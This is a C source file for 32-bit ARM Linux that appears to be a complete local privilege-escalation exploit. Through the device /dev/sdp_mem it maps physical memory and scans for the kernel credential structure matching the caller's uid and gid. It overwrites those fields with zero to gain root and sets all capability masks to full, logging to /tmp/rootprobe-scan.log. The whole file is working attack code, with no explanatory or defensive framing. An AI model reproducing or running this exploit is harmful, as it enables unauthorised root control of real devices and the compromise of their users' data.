typedef unsigned int u32;

static long sc0(long n) {
    register long r0 asm("r0") = 0;
    register long r7 asm("r7") = n;
    asm volatile("svc #0" : "+r"(r0) : "r"(r7) : "memory");
    return r0;
}
static long sc1(long n) {
    register long r0 asm("r0") = 0;
    register long r7 asm("r7") = n;
    asm volatile("svc #0" : "+r"(r0) : "r"(r7) : "memory");
    return r0;
}
static long sc2(long n, long a, long b) {
    register long r0 asm("r0") = a;
    register long r1 asm("r1") = b;
    register long r7 asm("r7") = n;
    asm volatile("svc #0" : "+r"(r0) : "r"(r1), "r"(r7) : "memory");
    return r0;
}
static long sc3(long n, long a, long b, long c) {
    register long r0 asm("r0") = a;
    register long r1 asm("r1") = b;
    register long r2 asm("r2") = c;
    register long r7 asm("r7") = n;
    asm volatile("svc #0" : "+r"(r0) : "r"(r1), "r"(r2), "r"(r7) : "memory");
    return r0;
}
static long sc6(long n, long a, long b, long c, long d, long e, long f) {
    register long r0 asm("r0") = a;
    register long r1 asm("r1") = b;
    register long r2 asm("r2") = c;
    register long r3 asm("r3") = d;
    register long r4 asm("r4") = e;
    register long r5 asm("r5") = f;
    register long r7 asm("r7") = n;
    asm volatile("svc #0" : "+r"(r0) : "r"(r1), "r"(r2), "r"(r3), "r"(r4), "r"(r5), "r"(r7) : "memory");
    return r0;
}

static unsigned slen(const char *s) { unsigned n = 0; while (s[n]) n++; return n; }
static void wstr(int fd, const char *s) { sc3(4, fd, (long)s, slen(s)); }
static void wnl(int fd) { sc3(4, fd, (long)"\n", 1); }
static void whex(int fd, u32 v) {
    char b[8];
    int i;
    for (i = 7; i >= 0; i--) {
        u32 d = v & 15u;
        b[i] = (char)(d < 10u ? ('0' + d) : ('a' + d - 10u));
        v >>= 4;
    }
    sc3(4, fd, (long)b, 8);
}
static void wdec(int fd, u32 v) {
    char b[12];
    int i = 12;
    if (!v) { b[--i] = '0'; }
    while (v) { b[--i] = (char)('0' + (v % 10u)); v /= 10u; }
    sc3(4, fd, (long)(b + i), (long)(12 - i));
}
static void logk(int fd, const char *k, u32 v) {
    if (fd < 0) return;
    wstr(fd, k); wstr(fd, "="); whex(fd, v); wnl(fd);
}
static void logd(int fd, const char *k, u32 v) {
    if (fd < 0) return;
    wstr(fd, k); wstr(fd, "="); wdec(fd, v); wnl(fd);
}

int run_payload(void) {
    u32 myuid = (u32)sc0(199);
    u32 mygid = (u32)sc0(200);
    int lf = (int)sc3(5, (long)"/tmp/rootprobe-scan.log", 577, 0644);
    wstr(lf, "START\n");
    logd(lf, "myuid", myuid);
    logd(lf, "mygid", mygid);
    if (myuid == 0u || myuid > 0x7fffffffu) {
        wstr(lf, "ALREADY_OR_INVALID\n");
        if (lf >= 0) sc2(6, lf, 0);
        return 0x13370001u;
    }
    long fd = sc3(5, (long)"/dev/sdp_mem", 2, 0);
    if (fd < 0) {
        logk(lf, "open_err", (u32)(-fd));
        if (lf >= 0) sc2(6, lf, 0);
        return 0x11111111u;
    }
    /* probe: map physical page 0x40008000 and log first words */
    long pm = sc6(192, 0, 0x1000, 1, 1, fd, 0x40008);
    if ((u32)pm >= 0xfffff000u) {
        logk(lf, "probe_err", (u32)(-pm));
    } else {
        u32 *pp = (u32 *)pm;
        logk(lf, "p0", pp[0]);
        logk(lf, "p1", pp[1]);
        logk(lf, "p2", pp[2]);
        logk(lf, "p3", pp[3]);
        sc2(91, pm, 0x1000);
    }

    u32 starts[2] = { 0x40000000u, 0x85000000u };
    u32 ends[2]   = { 0x53000000u, 0xb8000000u };
    u32 found = 0, mapped = 0, failed = 0;
    int r;
    for (r = 0; r < 2; r++) {
        u32 base;
        for (base = starts[r]; base < ends[r]; base += 0x100000u) {
            u32 len = ends[r] - base;
            if (len > 0x100000u) len = 0x100000u;
            long m = sc6(192, 0, (long)len, 3, 1, fd, (long)(base >> 12));
            if ((u32)m >= 0xfffff000u) {
                long m2 = sc6(192, 0, (long)len, 1, 1, fd, (long)(base >> 12));
                if ((u32)m2 >= 0xfffff000u) {
                    failed++;
                    if (failed <= 8) { logk(lf, "mapfail", base); logk(lf, "err", (u32)(-m2)); }
                    continue;
                }
                m = m2;
            }
            mapped++;
            u32 *p = (u32 *)m;
            u32 n = len >> 2;
            u32 i;
            for (i = 0; i + 18u <= n; i++) {
                if (p[i] != myuid) continue;
                u32 g = p[i + 1];
                if (g != mygid) continue;
                if (p[i + 2] != myuid || p[i + 4] != myuid || p[i + 6] != myuid) continue;
                if (p[i + 3] != g || p[i + 5] != g || p[i + 7] != g) continue;
                found++;
                logk(lf, "MATCH", base + (i << 2));
                logk(lf, " gid", g);
                /* zero uid,gid,suid,sgid,euid,egid,fsuid,fsgid */
                int k;
                for (k = 0; k < 8; k++) p[i + k] = 0u;
                /* permitted/effective/bset = full */
                p[i + 11] = 0xffffffffu; p[i + 12] = 0xffffffffu;
                p[i + 13] = 0xffffffffu; p[i + 14] = 0xffffffffu;
                p[i + 15] = 0xffffffffu; p[i + 16] = 0xffffffffu;
            }
            sc2(91, m, (long)len);
        }
    }
    logd(lf, "mapped", mapped);
    logd(lf, "failed", failed);
    logd(lf, "found", found);
    long uid = sc1(199);
    logd(lf, "uid_after", (u32)uid);
    wstr(lf, "DONE\n");
    sc2(6, lf, 0);
    if (found) return 0x13370000u | (found & 0xffffu);
    return 0xdeadbeefu;
}
